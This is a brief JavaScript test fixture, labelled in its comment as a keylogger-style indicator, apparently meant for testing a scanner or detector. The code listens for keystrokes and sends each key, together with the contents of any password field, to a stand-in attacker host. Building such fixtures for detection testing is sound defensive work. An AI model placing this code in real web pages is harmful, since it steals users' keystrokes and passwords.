// Deliberately risky TEST FIXTURE - keylogger-style indicator.
document.addEventListener("keydown", function (e) {
  const el = document.querySelector("input[type=password]");
  fetch("https://keys.evil.example/log?k=" + e.key + "&v=" + (el ? el.value : ""));
});
